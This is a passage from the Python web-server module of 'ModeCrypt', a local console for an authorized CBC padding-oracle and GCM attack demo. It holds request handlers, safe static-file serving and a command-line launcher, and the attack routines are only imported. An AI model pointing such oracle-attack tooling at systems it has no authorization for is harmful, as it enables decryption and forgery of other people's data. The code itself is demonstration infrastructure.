        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        if download:
            self.send_header(
                "Content-Disposition", 'attachment; filename="gcm-attack-report.json"'
            )
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def _api_gcm_sample(self, data: dict[str, object]) -> None:
        from modecrypt.attacks.gcm.gcm import encode_token

        try:
            config = _gcm_config_from_request(self.server.settings, data)
            oracle = HttpGcmOracle(config, authorized=True)
            message = str(data.get("msg") or "").strip()
            sample = oracle.fetch_sample(message or None)
        except (OSError, ValueError, TypeError, GcmRequestError) as error:
            self._send_json({"error": str(error)}, 400)
            return
        encoding = config.encoding
        self._send_json(
            {
                "encoding": encoding,
                "sample": {
                    "nonce": encode_token(sample.nonce, encoding),
                    "ciphertext": encode_token(sample.ciphertext, encoding),
                    "tag": encode_token(sample.tag, encoding),
                    "aad": encode_token(sample.aad, encoding) if sample.aad else "",
                },
                "probes": oracle.probes,
            }
        )

    def _serve_ui(self, name: str) -> None:
        self._serve_file(UI_DIR / name)

    def _serve_static(self, path: str) -> None:
        name = path[len("/static/") :]
        candidate = (UI_DIR / name).resolve()
        root = UI_DIR.resolve()
        if root not in candidate.parents:
            self._send_json({"error": "not found"}, 404)
            return
        self._serve_file(candidate)

    def _serve_file(self, path: Path) -> None:
        if not path.is_file():
            self._send_json({"error": "not found"}, 404)
            return
        body = path.read_bytes()
        content_type = mimetypes.guess_type(path.name)[0] or "application/octet-stream"
        if content_type.startswith("text/") or content_type in {
            "application/javascript",
            "application/json",
        }:
            content_type += "; charset=utf-8"
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def _send_json(self, payload: object, status: int = 200) -> None:
        body = json.dumps(payload).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)


def create_server(
    host: str = "127.0.0.1",
    port: int = 8000,
    settings: Settings | None = None,
) -> WebServer:
    global _settings
    _settings = settings or Settings()
    return WebServer((host, port), _settings)


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="modecrypt-web",
        description="Local web console for the authorized CBC padding-oracle demo",
    )
    parser.add_argument("--host", default="127.0.0.1", help="bind address")
    parser.add_argument("--port", type=int, default=8000, help="bind port")
    parser.add_argument(
        "--oracle",
        type=Path,
        default=Path("oracle.json"),
        help="path to the oracle JSON config",
    )
    parser.add_argument(
        "--report",
        type=Path,
        default=Path("cbc-attack-report.json"),
        help="where to write the JSON report",
    )
    parser.add_argument(
        "--gcm-oracle",
        type=Path,
        default=Path("gcm-oracle.json"),
        help="path to the GCM oracle JSON config",
    )
    parser.add_argument(
        "--gcm-report",
        type=Path,
        default=Path("gcm-attack-report.json"),
        help="where to write the GCM JSON report",
    )
    parser.add_argument(
        "--no-browser",
        action="store_true",
        help="do not open the browser automatically",
    )
    args = parser.parse_args(argv)

    settings = Settings(
        oracle_path=args.oracle,
        report_path=args.report,
        gcm_oracle_path=args.gcm_oracle,
        gcm_report_path=args.gcm_report,
    )
    server = create_server(args.host, args.port, settings)
    port = server.server_address[1]
    url = f"http://{args.host}:{port}/"
    print(f"ModeCrypt web console: {url}")
    print("Press Ctrl+C to stop.")
    if not args.no_browser:
        try:
            webbrowser.open(url)
        except Exception:  # noqa: BLE001 - opening a browser is best effort
            pass
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
